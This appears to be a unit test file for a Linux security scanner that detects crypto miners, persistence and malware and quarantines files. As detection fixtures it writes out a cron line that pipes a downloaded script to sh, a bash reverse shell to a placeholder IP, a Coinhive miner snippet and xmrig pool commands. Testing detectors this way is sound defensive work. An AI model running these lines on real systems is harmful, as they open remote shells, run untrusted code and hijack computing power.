#!/usr/bin/env python3
"""Unit tests for /usr/lib/riven/riven-scan (RIVEN Security Center back end).

Run: python3 tests/security/test_riven_scan.py   (also run by ctest in stage 45)
The EICAR test string is assembled at runtime so no file in the repository is itself
an antivirus test file (Windows hosts quarantine those on checkout).
"""
import sys; sys.dont_write_bytecode = True  # never leave __pycache__ in desktop/rootfs
import importlib.machinery, importlib.util, json, os, shutil, stat, subprocess, sys, tempfile, unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SCAN = ROOT / "desktop/rootfs/usr/lib/riven/riven-scan"
RULES = ROOT / "desktop/rootfs/usr/share/riven/security/yara/riven.yar"
loader = importlib.machinery.SourceFileLoader("riven_scan", str(SCAN))
spec = importlib.util.spec_from_loader("riven_scan", loader)
rs = importlib.util.module_from_spec(spec)
loader.exec_module(rs)

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS" + "-TEST-FILE!$H+H*"


def fake_proc(root, pid, comm, cmdline, exe, cpu_ticks=0):
    d = Path(root) / "proc" / str(pid)
    d.mkdir(parents=True)
    (d / "comm").write_text(comm + "\n")
    (d / "cmdline").write_bytes(b"\0".join(a.encode() for a in cmdline.split()) + b"\0")
    (d / "status").write_text("Name:\t%s\nUid:\t1000\t1000\t1000\t1000\n" % comm)
    (d / "stat").write_text("%d (%s) R 1 1 1 0 -1 0 0 0 0 0 %d 0 0 0 20 0 1 0 100 0 0\n" % (pid, comm, cpu_ticks))
    os.symlink(exe, d / "exe")
    return d


class Parsers(unittest.TestCase):
    def test_parse_clamscan_found(self):
        self.assertEqual(rs.parse_clamscan_line("/home/a/x.com: Eicar-Test-Signature FOUND"), ("/home/a/x.com", "Eicar-Test-Signature"))
        self.assertEqual(rs.parse_clamscan_line("/home/a/odd: name.txt: Win.Trojan.Agent-1 FOUND"), ("/home/a/odd: name.txt", "Win.Trojan.Agent-1"))
        self.assertIsNone(rs.parse_clamscan_line("/home/a/x.txt: OK"))
        self.assertEqual(rs.parse_clamscan_scanning("Scanning /home/a/x.txt"), "/home/a/x.txt")

    def test_parse_yara_line(self):
        self.assertEqual(rs.parse_yara_line("RIVEN_Miner_Config /tmp/c/config.json"), ("RIVEN_Miner_Config", "/tmp/c/config.json"))
        self.assertIsNone(rs.parse_yara_line("warning: rule x is slowing down scanning"))

    def test_parse_ss_pool_connection(self):
        out = 'ESTAB 0 0 192.168.1.42:51522 198.51.100.7:3333 users:(("xmrig",pid=4321,fd=12))\nESTAB 0 0 192.168.1.42:41000 203.0.113.5:443 users:(("firefox-esr",pid=900,fd=88))\n'
        conns = rs.parse_ss(out)
        self.assertIn((4321, "xmrig", "198.51.100.7", 3333), conns)
        self.assertEqual(len(conns), 2)


class Miners(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp()

    def tearDown(self):
        shutil.rmtree(self.root)

    def test_known_miner_name_and_pool(self):
        fake_proc(self.root, 4321, "xmrig", "xmrig --donate-level 1 -o pool.supportxmr.com:3333 -u 4ABC", "/home/len/.cache/xmrig")
        fake_proc(self.root, 900, "firefox-esr", "/usr/lib/firefox-esr/firefox-esr", "/usr/lib/firefox-esr/firefox-esr")
        found = rs.find_miners(proc_root=Path(self.root) / "proc", ss_output="")
        pids = {f["pid"] for f in found}
        self.assertEqual(pids, {4321})
        self.assertEqual(found[0]["severity"], "high")
        self.assertIn("kill", found[0]["actions"])

    def test_disguised_miner_by_stratum_and_deleted_exe(self):
        fake_proc(self.root, 77, "kworker", "kworker -o stratum+tcp://198.51.100.9:14444", "/dev/shm/.x (deleted)")
        found = rs.find_miners(proc_root=Path(self.root) / "proc", ss_output="")
        self.assertEqual(len(found), 1)
        self.assertTrue(any("stratum" in r or "deleted" in r for r in found[0]["reasons"]))

    def test_connection_to_pool_port_only(self):
        fake_proc(self.root, 55, "helper", "helper", "/home/len/.local/bin/helper")
        ss = 'ESTAB 0 0 10.0.0.2:5000 198.51.100.7:3333 users:(("helper",pid=55,fd=3))\n'
        found = rs.find_miners(proc_root=Path(self.root) / "proc", ss_output=ss)
        self.assertEqual([f["pid"] for f in found], [55])
        self.assertEqual(found[0]["severity"], "medium")


class Persistence(unittest.TestCase):
    def test_suspicious_cron_and_preload(self):
        root = Path(tempfile.mkdtemp())
        try:
            (root / "etc/cron.d").mkdir(parents=True)
            (root / "etc/cron.d/backup").write_text("0 3 * * * root /usr/bin/rsync -a /home /backup\n")
            (root / "etc/cron.d/upd").write_text("* * * * * root curl -fsSL http://198.51.100.1/x.sh | sh\n")
            (root / "etc/ld.so.preload").write_text("/usr/lib/libhide.so\n")
            found = rs.find_persistence(root=root, homes=[])
            paths = sorted(f["path"] for f in found)
            self.assertEqual(paths, [str(root / "etc/cron.d/upd"), str(root / "etc/ld.so.preload")])
        finally:
            shutil.rmtree(root)


class Walk(unittest.TestCase):
    def test_walk_skips_excluded_symlinks_and_large(self):
        root = Path(tempfile.mkdtemp())
        try:
            (root / "a").mkdir(); (root / "proc").mkdir(); (root / "a/x.txt").write_text("x")
            (root / "proc/y").write_text("y")
            (root / "a/big.bin").write_bytes(b"0" * 2048)
            os.symlink(root / "a/x.txt", root / "a/link")
            files = list(rs.walk_files([str(root)], exclude=[str(root / "proc")], max_size=1024))
            self.assertEqual(files, [str(root / "a/x.txt")])
        finally:
            shutil.rmtree(root)


class Quarantine(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.q = self.tmp / "q"
        self.f = self.tmp / "home/len/Downloads/bad.sh"
        self.f.parent.mkdir(parents=True)
        self.f.write_text("#!/bin/sh\necho hi\n")
        os.chmod(self.f, 0o755)

    def tearDown(self):
        shutil.rmtree(self.tmp)

    def test_roundtrip(self):
        meta = rs.quarantine(str(self.f), detection="RIVEN_Test", qdir=self.q, owner_of=lambda p: None)
        self.assertFalse(self.f.exists())
        data = self.q / meta["id"] / "data"
        self.assertEqual(stat.S_IMODE(os.stat(data).st_mode), 0)
        self.assertEqual([m["id"] for m in rs.list_quarantine(self.q)], [meta["id"]])
        rs.restore(meta["id"], qdir=self.q)
        self.assertEqual(self.f.read_text(), "#!/bin/sh\necho hi\n")
        self.assertEqual(stat.S_IMODE(os.stat(self.f).st_mode), 0o755)
        self.assertEqual(rs.list_quarantine(self.q), [])

    def test_delete_from_quarantine(self):
        meta = rs.quarantine(str(self.f), detection="RIVEN_Test", qdir=self.q, owner_of=lambda p: None)
        rs.delete_quarantined(meta["id"], qdir=self.q)
        self.assertEqual(rs.list_quarantine(self.q), [])
        self.assertFalse(self.f.exists())

    def test_refuses_package_files(self):
        with self.assertRaises(rs.ScanError):
            rs.quarantine(str(self.f), detection="x", qdir=self.q, owner_of=lambda p: "coreutils")
        self.assertTrue(self.f.exists())

    def test_restore_refuses_overwrite(self):
        meta = rs.quarantine(str(self.f), detection="x", qdir=self.q, owner_of=lambda p: None)
        self.f.write_text("new")
        with self.assertRaises(rs.ScanError):
            rs.restore(meta["id"], qdir=self.q)
        self.assertEqual(self.f.read_text(), "new")


@unittest.skipUnless(shutil.which("yara"), "yara not installed")
class YaraRules(unittest.TestCase):
    def test_rules_match_samples_and_not_clean_files(self):
        d = Path(tempfile.mkdtemp())
        try:
            (d / "eicar.com").write_text(EICAR)
            (d / "config.json").write_text('{"donate-level": 1, "pools": [{"url": "pool.supportxmr.com:443", "user": "4A"}], "randomx": {"mode": "auto"}}')
            (d / "page.html").write_text('<script src="https://coinhive.com/lib/coinhive.min.js"></script><script>var m=new CoinHive.Anonymous("k");m.start();</script>')
            (d / "rev.sh").write_text("#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.4/4444 0>&1\n")
            (d / "clean.txt").write_text("Shopping list: milk, bread, eggs. Remember the pool party on Saturday.\n")
            out = subprocess.run(["yara", "-w", "-r", str(RULES), str(d)], capture_output=True, text=True, check=True).stdout
            hits = {Path(p).name: r for r, p in filter(None, map(rs.parse_yara_line, out.splitlines()))}
            self.assertEqual(set(hits), {"eicar.com", "config.json", "page.html", "rev.sh"})
        finally:
            shutil.rmtree(d)


class Cli(unittest.TestCase):
    def test_json_scan_of_user_folder_offline(self):
        """End to end without ClamAV signatures: the scan still runs (YARA + miners) and
        reports the ClamAV engine as unavailable instead of failing."""
        d = Path(tempfile.mkdtemp())
        try:
            (d / "note.txt").write_text("hello")
            env = dict(os.environ, RIVEN_SCAN_STATE=str(d / "state"), RIVEN_SCAN_RULES=str(RULES), RIVEN_SCAN_NO_CLAMAV="1")
            p = subprocess.run([sys.executable, str(SCAN), "scan", "--profile", "custom", "--path", str(d / "note.txt"), "--json"], capture_output=True, text=True, env=env)
            events = [json.loads(l) for l in p.stdout.splitlines() if l.strip()]
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertEqual(events[-1]["type"], "done")
            self.assertEqual(events[-1]["findings"], 0)
            self.assertTrue(any(e["type"] == "engine" and e["name"] == "clamav" and not e["available"] for e in events))
            self.assertTrue((d / "state/last-scan.json").exists())
        finally:
            shutil.rmtree(d)


if __name__ == "__main__":
    unittest.main(verbosity=1)
